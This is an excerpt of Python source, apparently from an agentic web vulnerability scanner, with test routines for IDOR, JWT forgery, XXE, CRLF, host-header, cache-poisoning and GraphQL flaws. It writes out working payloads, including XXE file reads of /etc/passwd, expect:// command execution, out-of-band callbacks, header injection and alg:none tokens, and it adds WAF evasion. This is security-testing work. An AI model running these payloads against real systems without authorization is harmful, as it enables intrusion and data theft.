                served[test_id] = (m.group(1), int(m.group(2)))

        ok_objects = {i: sz for i, (c, sz) in served.items() if c == "200" and sz > 64}
        distinct_sizes = set(ok_objects.values())
        authed = bool(self._auth_cookies or self._auth_headers)
        if str(args.get("method", "GET")).upper() != "GET":
            return True, (
                "[*] POST IDOR enumeration completed; cross-identity authorization proof "
                "requires a second replayable identity/request template. No IDOR confirmed.\n"
                + "\n".join(results)
            )

        # ── TRUE authorization test (cross-identity) — the ONLY way to confirm IDOR. Differing
        #    response sizes across IDs are NORMAL for any listing endpoint and are NOT IDOR. ──
        if ok_objects:
            target_id = next(iter(ok_objects))
            turl = self._set_url_param(url, param, target_id, encode=True)
            if second_cookie:
                v_status, v_size, v_denied, _ = self._fetch_identity(turl, second_cookie)
                if v_status == "200" and not v_denied and v_size > 64:
                    return True, self._truncate(
                        f"[high] IDOR CONFIRMED — object {param}={target_id} is served to a DIFFERENT "
                        f"account's session (HTTP 200, {v_size}B, no auth wall). Cross-identity object "
                        f"access proven.\nURL: {turl}")
                results.insert(0, f"[*] IDOR NOT confirmed: object {param}={target_id} is NOT served to the "
                                  f"second identity (status {v_status}, denied={v_denied}).")
                return True, "\n".join(results)
            if authed:
                # Object served IDENTICALLY to an ANONYMOUS request while the app uses sessions ⇒
                # missing authorization on a would-be private object.
                a_status, a_size, a_denied, _ = self._fetch_identity(turl, "")
                if (a_status == "200" and not a_denied and a_size > 64
                        and abs(a_size - ok_objects[target_id]) <= max(64, int(ok_objects[target_id] * 0.1))):
                    results.insert(0, f"[medium] Object {param}={target_id} is served IDENTICALLY to an "
                                      f"ANONYMOUS request (no session). If it is meant to be user-private this "
                                      f"is broken access control — confirm it is not intentionally public.")
                    return True, "\n".join(results)

        # Enumeration-only signal — explicitly NOT a confirmed IDOR (kills the size-diff FP).
        if len(ok_objects) >= 2 and len(distinct_sizes) >= 2:
            results.insert(0, f"[info] {len(ok_objects)} IDs return distinct 200 objects (enumerable). This "
                              f"is NOT a confirmed IDOR — distinct records are normal for a listing endpoint. "
                              f"To confirm, pass other_cookie=<second account's session> for a cross-identity "
                              f"check, or verify these objects are meant to be private.")
        else:
            results.insert(0, "[*] No IDOR signal (no multiple distinct 200 objects).")
        return True, "\n".join(results)

    def _tool_jwt_test(self, args: dict) -> tuple[bool, str]:
        """Test JWT token for common vulnerabilities."""
        token = args.get("token", "")
        url = self._validate_url(args.get("url", "")) if args.get("url") else ""
        
        if not token and url:
            # Try to extract JWT from response (auth-aware: authed responses often carry the token)
            out, err, code = self._curl(url, head=True, timeout=15)
            resp = out or err or ""
            import re as _re
            jwt_match = _re.search(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+', resp)
            if jwt_match:
                token = jwt_match.group(0)
        
        if not token:
            return True, "[*] No JWT token found or provided."
        
        results = [f"[*] Testing JWT: {token[:50]}..."]
        
        # Decode header and payload (base64)
        parts = token.split(".")
        if len(parts) != 3:
            return True, "[*] Invalid JWT format (not 3 parts)."
        
        import base64
        try:
            # Decode header
            header_b64 = parts[0] + "=" * (4 - len(parts[0]) % 4)
            header = base64.urlsafe_b64decode(header_b64).decode("utf-8", errors="replace")
            results.append(f"Header: {header}")
            
            # Sample token uses alg:none — noteworthy but NOT proof the SERVER accepts a
            # forged none token (that is proven only by the differential test below).
            if '"alg":"none"' in header.lower().replace(" ", ""):
                results.append("[*] Sample token header declares alg:none — verify server enforcement (differential test below).")
            if '"hs256"' in header.lower():
                results.append("[!] HS256 used - check for algorithm confusion attack (HS256→RS256)")
            
            # Decode payload
            payload_b64 = parts[1] + "=" * (4 - len(parts[1]) % 4)
            payload = base64.urlsafe_b64decode(payload_b64).decode("utf-8", errors="replace")
            results.append(f"Payload: {payload}")
            
            # Check expiration
            import json as _json
            try:
                payload_data = _json.loads(payload)
                exp = payload_data.get("exp")
                if exp:
                    import time as _time
                    if exp < _time.time():
                        results.append("[!] Token EXPIRED!")
                    else:
                        results.append(f"[*] Expires: {datetime.fromtimestamp(exp).isoformat()}")
                else:
                    results.append("[!] No expiration (exp) claim - token never expires!")
                
                if "admin" in str(payload_data).lower() or "role" in str(payload_data).lower():
                    results.append("[!] Privilege-related claims found - test for privilege escalation")
            except Exception:
                pass
                
        except Exception as e:
            results.append(f"[*] Decode error: {e}")
        
        # Differential 'none' algorithm test. A bare 200 proves NOTHING — most pages
        # return 200 regardless of any Authorization header (this was the source of the
        # JWT-none false positive). Real proof requires: an INVALID token is rejected
        # AND the forged 'none' token is accepted with real content at the SAME endpoint.
        none_token = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
        none_jwt = f"{none_token}.{parts[1]}."
        if url:
            # Route through the central _curl so stealth/WAF flags match the rest of the scan. Keep
            # use_auth=False so the real session jar is NOT attached — the forged token must stand
            # alone, or the session cookie would mask the result.
            def _auth_status(bearer: str) -> tuple:
                hdrs = {"Authorization": f"Bearer {bearer}"} if bearer else None
                o, _, _ = self._curl(url, headers=hdrs, use_auth=False, include_response_headers=False,
                                     follow=False, extra="-o /dev/null -w '%{http_code}:%{size_download}'",
                                     timeout=15)
                m = re.match(r'(\d{3}):(\d+)', (o or "").strip())
                return (m.group(1), int(m.group(2))) if m else ("0", 0)

            none_st = _auth_status(none_jwt)             # forged alg:none token
            invalid_st = _auth_status("aaaa.bbbb.cccc")  # structurally-invalid token
            noauth_st = _auth_status("")                 # NO Authorization header

            # A real bypass requires the endpoint to actually GATE access: no-token AND invalid-token
            # must both be rejected, while the forged 'none' token is accepted with substantive
            # content. Requiring the no-auth rejection is what removes the false positive on an
            # endpoint that simply returns 200 to anonymous but 401 to a malformed Bearer.
            if (noauth_st[0] in ("401", "403", "302") and invalid_st[0] in ("401", "403")
                    and none_st[0] == "200" and none_st[1] > 64):
                results.append(
                    f"[!!!] CRITICAL: JWT 'none' algorithm ACCEPTED — no-token → {noauth_st[0]}, invalid "
                    f"token → {invalid_st[0]}, forged 'none' token → 200 ({none_st[1]}B). The 'none' token "
                    f"grants access that neither no-token nor an invalid token gets. Auth bypass CONFIRMED.")
            elif none_st[0] == "200" and (invalid_st[0] == "200" or noauth_st[0] == "200"):
                results.append(
                    "[*] 'none' test INCONCLUSIVE — this endpoint returns 200 with an INVALID token or with "
                    "NO token, so it does not enforce JWT auth here. NOT a finding (point --url at a "
                    "JWT-protected endpoint to test properly).")
            else:
                results.append(
                    f"[*] 'none' alg rejected (no-auth={noauth_st[0]}, invalid={invalid_st[0]}, none={none_st[0]}).")
        else:
            results.append("[*] No --url given — cannot verify server enforcement; alg:none is UNVERIFIED "
                           "(do NOT report as a finding without a protected endpoint).")

        return True, "\n".join(results)

    def _tool_xxe_test(self, args: dict) -> tuple[bool, str]:
        """Deep XML External Entity test: classic + parameter-entity file read,
        php://filter base64 source disclosure, expect:// command execution, XInclude
        (works when a DOCTYPE is stripped), across both application/xml and text/xml,
        plus BLIND out-of-band detection via the OAST server when in-band is silent.
        Auth-aware and WAF-evading via _curl."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"

        inband = [
            # classic internal entity
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            # parameter entity (bypasses some naive filters)
            '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd">'
            '<!ENTITY x "s%p;e">]><r>&x;</r>',
            # php://filter base64 → source disclosure of /etc/passwd (defeats mangling)
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
            '"php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>',
            # expect:// wrapper → command execution
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>',
            # XInclude (no DOCTYPE needed — for endpoints that strip DOCTYPE)
            '<?xml version="1.0"?><foo xmlns:xi="http://www.w3.org/2001/XInclude">'
            '<xi:include parse="text" href="file:///etc/passwd"/></foo>',
        ]
        # Baseline: a benign XML doc with NO entities. Any /etc/passwd or uid/gid signature already
        # present HERE is the app's own content (CTF hint, docs, phpinfo), not XXE — so every in-band
        # oracle below requires its signature to be ABSENT from this baseline.
        import base64 as _b64
        _bl_out, _, _ = self._curl(
            url, method="POST", data='<?xml version="1.0"?><foo>xxebaseline</foo>',
            headers={"Content-Type": "application/xml"},
            include_response_headers=False, follow=False, timeout=15)
        baseline = _bl_out or ""
        pw_in_base = ("root:x:0:0:" in baseline)
        id_in_base = bool(re.search(r'uid=\d+.*gid=\d+', baseline))

        def _b64_passwd(body: str) -> str:
            for blob in re.findall(r'[A-Za-z0-9+/]{40,}={0,2}', body):
                try:
                    dec = _b64.b64decode(blob + "=" * (-len(blob) % 4)).decode("utf-8", "ignore")
                except Exception:
                    continue
                if "root:x:0:0:" in dec:
                    return dec
            return ""

        for ct in ("application/xml", "text/xml"):
            for payload in inband:
                out, err, _ = self._curl(
                    url, method="POST", data=payload, headers={"Content-Type": ct},
                    include_response_headers=False, follow=False, timeout=20)
                resp = out or err or ""
                if "root:x:0:0:" in resp and not pw_in_base:
                    return True, self._truncate(
                        f"[!!!] XXE CONFIRMED - /etc/passwd disclosed (Content-Type {ct}, absent from baseline)!\n"
                        f"Payload: {payload[:130]}\n\n{resp[:800]}")
                if re.search(r'uid=\d+.*gid=\d+', resp) and not id_in_base:
                    return True, self._truncate(
                        f"[!!!] XXE→RCE CONFIRMED via expect:// (Content-Type {ct}, absent from baseline)!\n\n{resp[:400]}")
                if "base64" in payload and not pw_in_base:
                    dec = _b64_passwd(resp)
                    if dec:
                        return True, self._truncate(
                            f"[!!!] XXE CONFIRMED via php://filter base64 (Content-Type {ct})!\n\n{dec[:500]}")

        # Blind (OOB) XXE — external entity beacons to the OAST server.
        if getattr(self, "_oob_server", None) and getattr(self._oob_server, "is_active", False):
            try:
                oob = self._oob_server.generate_payload("xxe", url, "")
                cb, cid = oob.get("http_callback", ""), oob.get("canary_id", "")
                if cb:
                    p = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "{cb}">]>'
                         f'<foo>&xxe;</foo>')
                    self._curl(url, method="POST", data=p, headers={"Content-Type": "application/xml"},
                               include_response_headers=False, follow=False, timeout=20)
                    import time as _t
                    _t.sleep(4)
                    if self._oob_server.has_interaction(cid, wait_seconds=5):
                        return True, self._truncate(
                            f"[!!!] BLIND XXE CONFIRMED via OOB callback — target parsed an external "
                            f"entity and beaconed to {cb} (canary {cid}).")
            except Exception as _e:
                logger.debug(f"[xxe oob] {_e}")

        return True, ("[*] XXE not detected (in-band file read / php filter / expect / XInclude / OOB). "
                      "Endpoint may not parse XML or blocks external entities.")

    def _tool_crlf_test(self, args: dict) -> tuple[bool, str]:
        """Deep CRLF / HTTP response-splitting test. Injects a UNIQUE canary header
        via CR-LF (and LF-only, and double-URL-encoded for apps that decode twice),
        plus a Set-Cookie split, then confirms the canary lands in the RESPONSE
        HEADER block (not the body — avoids reflection false positives). Auth-aware."""
        import uuid as _uuid
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "")
        can = _uuid.uuid4().hex[:8]
        hdr_name = f"x-crlf-{can}"
        payloads = [
            f"%0d%0a{hdr_name}: injected",          # CRLF
            f"%0a{hdr_name}: injected",             # LF only (many servers accept)
            f"%E5%98%8A%E5%98%8D{hdr_name}: injected",  # unicode CRLF (ｊ overlong trick)
            f"%250d%250a{hdr_name}: injected",      # double URL-encoded (decoded twice)
            f"%0d%0aSet-Cookie: crlf{can}=1",       # response header (cookie) injection
        ]
        for payload in payloads:
            # The payload carries pre-encoded CRLF (%0d%0a) plus a header "name: value" that contains
            # a literal space — encode the space to %20 so curl's request line is not mangled (a raw
            # space would split the URL and the injected header would never be sent), but keep the
            # %0d%0a verbatim (encode=False / no re-quoting of '%').
            safe_payload = payload.replace(" ", "%20")
            if param:
                out, err, _ = self._send_param_request(
                    url, param, safe_payload, args, payload_encoded=True, head=True, timeout=15)
                test_url = self._set_url_param(url, param, safe_payload, encode=False)
            else:
                test_url = f"{url.rstrip('/')}/{safe_payload}"
                out, err, _ = self._curl(test_url, head=True, timeout=15)
            head_block = (out or err or "")
            low = head_block.lower()
            if f"{hdr_name}: injected" in low:
                return True, self._truncate(
                    f"[!!!] CRLF INJECTION / HTTP RESPONSE SPLITTING CONFIRMED!\n"
                    f"Injected header '{hdr_name}' appears in the RESPONSE headers.\n"
                    f"Payload: {payload}\nParam: {param or '(path)'}\nURL: {url}\n\n{head_block[:400]}")
            if f"set-cookie: crlf{can}=1" in low:
                return True, self._truncate(
                    f"[!!!] CRLF INJECTION CONFIRMED — attacker-controlled Set-Cookie injected "
                    f"(session fixation / cache issues).\nPayload: {payload}\nURL: {url}")
        return True, f"[*] CRLF injection not detected for {url} (param {param or '(path)'})."

    def _tool_host_header_test(self, args: dict) -> tuple[bool, str]:
        """Host-header / X-Forwarded-Host injection. Uses a UNIQUE canary host (not fixed strings
        like 'localhost'/'evil.com' that appear naturally in nav/sitemaps) and confirms ONLY when the
        canary is reflected in the response AND absent from the baseline — a redirect Location /
        absolute-URL / <base href> context is rated high (password-reset poisoning / cache). Routes
        through the central _curl so auth + stealth + WAF flags match the rest of the scan (the old
        version hand-built raw `curl` via _ssh, unauthenticated)."""
        import uuid as _uuid
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        canary = f"evil{_uuid.uuid4().hex[:10]}.example.com"
        base_out, _, _ = self._curl(url, include_response_headers=True, follow=False, timeout=15)
        baseline = (base_out or "").lower()
        if canary in baseline:                       # astronomically unlikely, but stay correct
            return True, "[*] Host-header test inconclusive (canary collision)."
        header_sets = [
            {"Host": canary},
            {"X-Forwarded-Host": canary},
            {"X-Forwarded-Host": canary, "X-Host": canary, "X-Forwarded-Server": canary},
        ]
        for hdrs in header_sets:
            out, _, _ = self._curl(url, headers=hdrs, include_response_headers=True, follow=False, timeout=15)
            resp = out or ""
            low = resp.lower()
            if canary not in low:
                continue
            # Reflected AND absent from baseline → real injection. Classify the context.
            in_redirect = bool(re.search(
                rf'(?im)^(location|content-location|refresh)\s*:[^\n]*{re.escape(canary)}', resp))
            in_abs_url = bool(re.search(
                rf'(?i)(https?://{re.escape(canary)}|<base[^>]+href=["\']?https?://{re.escape(canary)})', resp))
            if in_redirect or in_abs_url:
                return True, self._truncate(
                    f"[high] HOST-HEADER INJECTION — attacker host '{canary}' (sent via {list(hdrs)}) is "
                    f"reflected into a {'redirect Location' if in_redirect else 'absolute URL / <base>'} and "
                    f"is absent from the baseline. Enables password-reset poisoning / web-cache poisoning.\n"
                    f"URL: {url}")
            return True, self._truncate(
                f"[medium] Host header '{canary}' (via {list(hdrs)}) reflected in the response body "
                f"(absent from baseline). Confirm it reaches a security-relevant sink (reset link, "
                f"absolute URL, cache key) before rating high.\nURL: {url}")
        return True, f"[*] No host-header injection on {url} (canary not reflected)."

    def _tool_cache_poison_test(self, args: dict) -> tuple[bool, str]:
        """Web cache poisoning via unkeyed headers. Uses a UNIQUE canary host (not a fixed '/admin' /
        'evil.com' substring that occurs naturally on nearly every site), requires the canary to be
        REFLECTED in the response AND ABSENT from a baseline fetch, and rates HIGH only when a cache
        indicator proves the response is cacheable. Routes through the central _curl (auth/stealth/WAF)
        — the old version hand-built raw curl via _ssh and flagged any page containing '/admin'."""
        import uuid as _uuid
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"

        bout, _, _ = self._curl(url, include_response_headers=True, follow=False, timeout=15)
        baseline = bout or ""
        base_low = baseline.lower()

        def _cacheable(resp: str) -> bool:
            if re.search(r'(?im)^(x-cache|cf-cache-status|age|x-varnish|x-cache-hits|x-drupal-cache|'
                         r'x-proxy-cache|fastly-|x-served-by)\s*:', resp):
                return True
            return bool(re.search(r'(?im)^cache-control\s*:[^\n]*\bpublic\b', resp)) and \
                not re.search(r'(?im)^cache-control\s*:[^\n]*\b(no-store|private)\b', resp)

        # 1) Unkeyed-header reflection → cache poisoning (the canonical oracle).
        canary = f"cp{_uuid.uuid4().hex[:8]}.example.com"
        if canary not in base_low:
            for hdr in ("X-Forwarded-Host", "X-Forwarded-Server", "X-Host", "X-Forwarded-Scheme"):
                val = canary if hdr != "X-Forwarded-Scheme" else f"http://{canary}"
                out, _, _ = self._curl(url, headers={hdr: val}, include_response_headers=True,
                                       follow=False, timeout=15)
                resp = out or ""
                if canary in resp.lower() and canary not in base_low:
                    if _cacheable(resp):
                        return True, self._truncate(
                            f"[high] WEB CACHE POISONING — unkeyed header '{hdr}: {canary}' is reflected in "
                            f"the response (absent from baseline) AND the response is cacheable, so a "
                            f"poisoned entry can be served to other users.\nURL: {url}")
                    return True, self._truncate(
                        f"[low] Unkeyed header '{hdr}: {canary}' is reflected (absent from baseline) but no "
                        f"cache indicator was seen — confirm cacheability before rating higher.\nURL: {url}")

        # 2) Routing-override headers (ACL bypass), conservative: a BOGUS override path must change the
        #    response vs baseline (proving the header is honored). Not a '/admin' substring match.
        results = []
        for hdr in ("X-Original-URL", "X-Rewrite-URL"):
            probe = f"/zz-{_uuid.uuid4().hex[:6]}"
            out, _, _ = self._curl(url, headers={hdr: probe}, include_response_headers=True,
                                   follow=False, timeout=15)
            resp = out or ""
            if resp and not self._looks_like_block(resp) and self._len_ratio(resp, baseline) < 0.7:
                results.append(f"[medium] Routing-override header '{hdr}' appears honored (a bogus path "
                               f"changed the response vs baseline) — test access-control bypass to internal "
                               f"paths (e.g. /admin) manually.")
        if results:
            return True, self._truncate("\n".join(results) + f"\nURL: {url}")
        return True, f"[*] No cache-poisoning / routing-override vector detected on {url}."

    def _tool_web_audit(self, args: dict) -> tuple[bool, str]:
        from agenticscanner.scanners.web_audit import run_web_audit_sync
        import random

        def _bool_arg(value, default):
            if isinstance(value, bool):
                return value
            if isinstance(value, (int, float)):
                return value != 0
            if isinstance(value, str):
                normalized = value.strip().lower()
                if normalized in ("true", "1", "yes", "on"):
                    return True
                if normalized in ("false", "0", "no", "off"):
                    return False
            return default

        url = self._validate_url(args.get("url", "")) or self._get_target()
        if not url:
            return False, "ERROR: Invalid URL"
        if not url.startswith("http"):
            url = "http" + url
        # Deduplication: key by auth state so a post-login authenticated re-run is NOT
        # skipped after the pre-login autorun, and tolerate lightweight test executors.
        auth_scope = "auth" if getattr(self, "_auth_cookies", None) else "anon"
        already_tested = getattr(self, "_already_tested", None)
        if callable(already_tested) and already_tested("web_audit", url, auth_scope):
            return True, f"[*] web_audit SKIPPED — already executed on {url} (session scope: {auth_scope})"
        try:
            max_pages = int(args.get("max_pages", 25))
        except (OverflowError, TypeError, ValueError):
            max_pages = 25
        max_pages = max(1, min(max_pages, 60))
        try:
            max_points = int(args.get("max_points", 60))
        except (OverflowError, TypeError, ValueError):
            max_points = 60
        max_points = max(0, min(max_points, 200))
        # Same stealth + auth posture as _curl so the audit blends in and rides the session.
        headers = {
            "User-Agent": random.choice(self._REAL_USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        }
        for k, v in (self._auth_headers or {}).items():
            headers[k] = v
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        oob = None
        if self._oob_server:
            try:
                active = self._oob_server.is_active() if callable(getattr(self._oob_server, "is_active", None)) \
                    else bool(getattr(self._oob_server, "is_active", False))
                if active:
                    oob = self._oob_server
                    try:
                        oob._wa_target = url
                    except Exception:
                        pass
            except Exception:
                oob = None
        proxy = os.getenv("WEB_AUDIT_PROXY", "")  # optional Kali SOCKS/HTTP proxy for Kali-only targets
        # Headless render-crawl (Playwright): discover XHR/fetch API calls, SPA routes and forms the
        # HTTP crawler can't see on modern/SPA apps, and feed them to the deterministic auditor as
        # extra_requests. Gated by env (default on) + arg; fully best-effort (never fails the audit).
        extra_requests, rc_note = [], ""
        render = _bool_arg(args.get("render", os.getenv("WEB_AUDIT_RENDER", "true")), True)
        if render:
            try:
                extra_requests, rc_note = self._render_crawl_endpoints(url, headers=headers)
            except Exception as e:
                rc_note = f"render-crawl error: {type(e).__name__}"

        # Revalidate queued browser/API discoveries at the audit boundary before forwarding.
        pool = getattr(self, "_discovered_requests", None)
        if not isinstance(pool, list):
            pool = []
        cap = self._discovered_request_limit()
        forwarded, forwarded_keys = [], set()

        def _validated_request(request):
            if not isinstance(request, dict):
                return None
            method = request.get("method", "GET")
            if not isinstance(method, str):
                return None
            method = method.strip().upper()
            if method not in ("GET", "POST", "PUT", "PATCH", "DELETE"):
                return None
            raw_url = request.get("url")
            if not isinstance(raw_url, str) or len(raw_url) > 2048:
                return None
            validated_url = self._validate_url(raw_url)
            if not validated_url:
                return None
            try:
                parsed_url = urlparse(validated_url)
                if parsed_url.scheme not in ("http", "https") or not parsed_url.hostname:
                    return None
                scope = getattr(self, "_scope_manager", None)
                if scope and not scope.is_in_scope(validated_url):
                    return None
            except Exception:
                return None

            body = request.get("body", "") or ""
            if not isinstance(body, str):
                return None
            try:
                if len(body.encode("utf-8")) > 16384:
                    return None
            except UnicodeEncodeError:
                return None
            content_type = request.get("content_type", "")
            if (not isinstance(content_type, str) or len(content_type) > 256
                    or "\r" in content_type or "\n" in content_type):
                return None
            raw_headers = request.get("headers") or {}
            if not isinstance(raw_headers, dict) or len(raw_headers) > 16:
                return None
            safe_headers = {}
            allowed_headers = {
                "content-type", "authorization", "x-requested-with", "accept", "cookie",
                "user-agent", "accept-language",
            }
            total_header_bytes = 0
            for name, value in raw_headers.items():
                if not isinstance(name, str) or not isinstance(value, str):
                    return None
                if (name.lower() not in allowed_headers or len(name) > 128 or len(value) > 4096
                        or "\r" in value or "\n" in value):
                    return None
                try:
                    total_header_bytes += len(name.encode("utf-8")) + len(value.encode("utf-8"))
                except UnicodeEncodeError:
                    return None
                if total_header_bytes > 8192:
                    return None
                safe_headers[name] = value
            cleaned = {
                "method": method,
                "url": validated_url,
                "body": body,
                "content_type": content_type,
                "headers": safe_headers,
            }
            key = (method, validated_url.split("#", 1)[0], body)
            return cleaned, key

        for request in list(pool) + list(extra_requests or []):
            validated = _validated_request(request)
            if not validated:
                continue
            cleaned, key = validated
            if key in forwarded_keys:
                continue
            if len(forwarded) >= cap:
                break
            forwarded_keys.add(key)
            forwarded.append(cleaned)

        crawl = _bool_arg(args.get("crawl", True), True)
        time_checks = _bool_arg(args.get("time_checks", True), True)
        timeout = float(args.get("timeout", 12.0))
        overall_timeout = args.get("overall_timeout")
        if overall_timeout is not None:
            overall_timeout = max(0.0, float(overall_timeout))
        from agenticscanner.infra.identity_session import identity_context, record_audit_identity
        bound_identity = identity_context(self, url)
        try:
            result = run_web_audit_sync(
                url, overall_timeout=overall_timeout,
                oob=oob, proxy=proxy, max_pages=max_pages, max_points=max_points,
                headers=headers, time_checks=time_checks, crawl=crawl,
                extra_requests=forwarded, timeout=timeout)
        except Exception as e:
            return False, f"web_audit error: {type(e).__name__}: {e}"
        identity_operations = result.pop("_identity_operations", [])
        if rc_note and any(marker in rc_note.lower() for marker in (
                "skipped", "failed", "unavailable", "error")):
            result.setdefault("coverage", {}).setdefault("stages", []).append({
                "stage": "render_crawl",
                "status": "blocked",
                "reason": "browser_unavailable_static_fallback",
            })
            result["coverage"]["status"] = "incomplete"
            result["incomplete"] = True
        from agenticscanner.infra.api_session import record_api_audit
        try:
            api_context_ok = record_api_audit(self, bound_identity, result, identity_operations)
        except (ValueError, TypeError):
            api_context_ok = False
        if not api_context_ok:
            result["incomplete"] = True
            if result.get("coverage"):
                result["coverage"]["status"] = "incomplete"
                result["coverage"].setdefault("stages", []).append({"stage": "point", "status": "error", "reason": "invalid_response"})
        if result.get("coverage"):
            changed = identity_context(self)["fingerprint"] != bound_identity["fingerprint"]
            if changed:
                result["incomplete"] = True
                result["coverage"]["status"] = "incomplete"
                result["coverage"].setdefault("stages", []).append({"stage": "login", "status": "error", "reason": "context_changed"})
            identity_name = bound_identity["role"] if bound_identity["verified"] or not bound_identity["auth_configured"] else "unverified"
            result["coverage"]["authentication"] = {"verified": bound_identity["verified"] and not changed,
                "status": "verified" if bound_identity["verified"] and not changed else "unverified",
                "role": identity_name, "reason": "context_changed" if changed else
                    "protected_resource_marker_confirmed" if bound_identity["verified"] else "not_requested"}
            from agenticscanner.infra.identity_coverage import identity_operation_id
            point_targets = {}
            for operation in identity_operations:
                try:
                    point_targets[identity_operation_id(operation["url"], operation["method"])] = operation["url"]
                except (KeyError, TypeError, ValueError):
                    continue
            for point in result["coverage"].get("active", {}).get("points", []):
                target = point_targets.get(point.get("operation_id"))
                target_context = identity_context(self, target) if target else None
                verified_target = target_context is not None and target_context["verified"]
                point["identity"] = (bound_identity["role"]
                    if not changed and (verified_target or not bound_identity["auth_configured"])
                    else "unverified")
            from copy import deepcopy
            from hashlib import sha256
            if not hasattr(self, "_web_audit_coverage"):
                self._web_audit_coverage = []
            coverage_snapshot = {"seed_id": sha256(url.encode()).hexdigest()[:20],
                                 "coverage": deepcopy(result["coverage"])}
            self._web_audit_coverage.append(coverage_snapshot)
        if result.get("error"):
            return False, f"web_audit error: {result['error']}"

        if pool and forwarded_keys and not result.get("incomplete"):
            remaining = []
            for request in pool:
                validated = _validated_request(request)
                if not validated or validated[1] not in forwarded_keys:
                    remaining.append(request)
            self._discovered_requests = remaining

        findings = result.get("findings", [])
        discovered = result.get("discovered", [])
        import inspect
        ingest = self._ingest_web_audit
        if len(inspect.signature(ingest).parameters) >= 3:
            ingest(url, result, identity_operations)
        else:
            ingest(url, result)
        engine = getattr(self, "_engine_ref", None)
        if engine is not None and hasattr(engine, "target") and hasattr(engine, "kb"):
            try:
                if not record_audit_identity(engine, bound_identity, result, identity_operations):
                    result["incomplete"] = True
                    if result.get("coverage"):
                        result["coverage"]["status"] = "incomplete"
                        result["coverage"]["authentication"].update(verified=False, status="unverified", reason="context_changed")
                        result["coverage"].setdefault("stages", []).append({"stage": "login", "status": "error", "reason": "context_changed"})
            except (ValueError, TypeError):
                result["incomplete"] = True
                if result.get("coverage"):
                    result["coverage"]["status"] = "incomplete"
                    result["coverage"].setdefault("stages", []).append({"stage": "point", "status": "error", "reason": "invalid_response"})
            if result.get("coverage"):
                coverage_snapshot["coverage"] = deepcopy(result["coverage"])

        lines = [f"[web_audit] crawled {result.get('pages', 0)} page(s), "
                 f"{result.get('insertion_points', 0)} insertion point(s), "
                 f"{len(findings)} finding(s), {len(discovered)} URL(s) discovered."]
        if rc_note:
            lines.append(f"[render-crawl] {rc_note}")
        confirmed = [f for f in findings if f.get("verified")]
        if confirmed:
            lines.append(f"\n[!!!] CONFIRMED ({len(confirmed)}):")
            for f in confirmed[:30]:
                lines.append(f"  [{(f.get('severity', '?')).upper()}] {f.get('category')} in "
                             f"'{f.get('param', '')}' @ {f.get('url', '')}\n       {str(f.get('evidence', ''))[:160]}")
        other = [f for f in findings if not f.get("verified")]
        if other:
            lines.append(f"\n[*] Passive/unverified ({len(other)}):")
            for f in other[:15]:
                lines.append(f"  [{f.get('severity', '?')}] {f.get('category')} @ {f.get('url', '')}")
        if discovered:
            lines.append("\nDiscovered URLs (sample):")
            lines.extend(f"  {u}" for u in discovered[:25])
        if result.get("incomplete"):
            lines.insert(0, "INCOMPLETE: some configured work failed, was blocked or remained unattempted; findings are retained.")
        return not result.get("incomplete", False), self._truncate("\n".join(lines), 9000)

    _CRAWL_AVOID = ("logout", "signout", "sign-out", "log-out", "delete", "destroy", "/api/logout")

    def _tool_graphql_test(self, args: dict) -> tuple[bool, str]:
        """Test GraphQL endpoint for introspection, batch queries, subscriptions, and common vulnerabilities."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        _json_ct = {"Content-Type": "application/json"}

        # Test common GraphQL endpoints
        endpoints = [url] if "graphql" in url.lower() else [
            f"{url}/graphql", f"{url}/graphiql", f"{url}/api/graphql",
            f"{url}/v1/graphql", f"{url}/query",
        ]

        introspection_query = '{"query":"{ __schema { types { name fields { name type { name } } } } }"}'

        results = []
        gql_endpoint = None
        for ep in endpoints:
            # _curl adds session + WAF-evasion so introspection isn't blocked by a WAF.
            out, err, code = self._curl(
                ep, method="POST", data=introspection_query, headers=_json_ct,
                include_response_headers=False, follow=False, post_pipe="| head -200", timeout=20)
            resp = out or err or ""
            if "__schema" in resp or "__type" in resp:
                results.append(f"[!!!] GraphQL INTROSPECTION ENABLED at {ep}!")
                results.append(resp[:2000])
                gql_endpoint = ep
                break
            elif "graphql" in resp.lower() or "query" in resp.lower():
                results.append(f"[*] GraphQL endpoint found at {ep} but introspection may be disabled.")
                gql_endpoint = ep

        if gql_endpoint:
            # Test batch query DoS (query batching / alias-based)
            batch_query = '[{"query":"{ __typename }"},{"query":"{ __typename }"},{"query":"{ __typename }"}]'
            out_b, _, _ = self._curl(
                gql_endpoint, method="POST", data=batch_query, headers=_json_ct,
                include_response_headers=False, follow=False, post_pipe="| head -100", timeout=15)
            resp_b = out_b or ""
            if "__typename" in resp_b and resp_b.count("__typename") >= 2:
                results.append("[!] GraphQL BATCH QUERIES accepted — potential DoS/rate-limit bypass")

            # Test deeply nested query (resource exhaustion)
            nested = '{"query":"{ __schema { types { fields { type { fields { type { name } } } } } } }"}'
            out_n, _, _ = self._curl(
                gql_endpoint, method="POST", data=nested, headers=_json_ct,
                include_response_headers=False, follow=False, post_pipe="| head -50", timeout=15)
            resp_n = out_n or ""
            if "error" not in resp_n.lower() and len(resp_n) > 50:
                results.append("[!] Deep nested query accepted — no query depth limit detected")

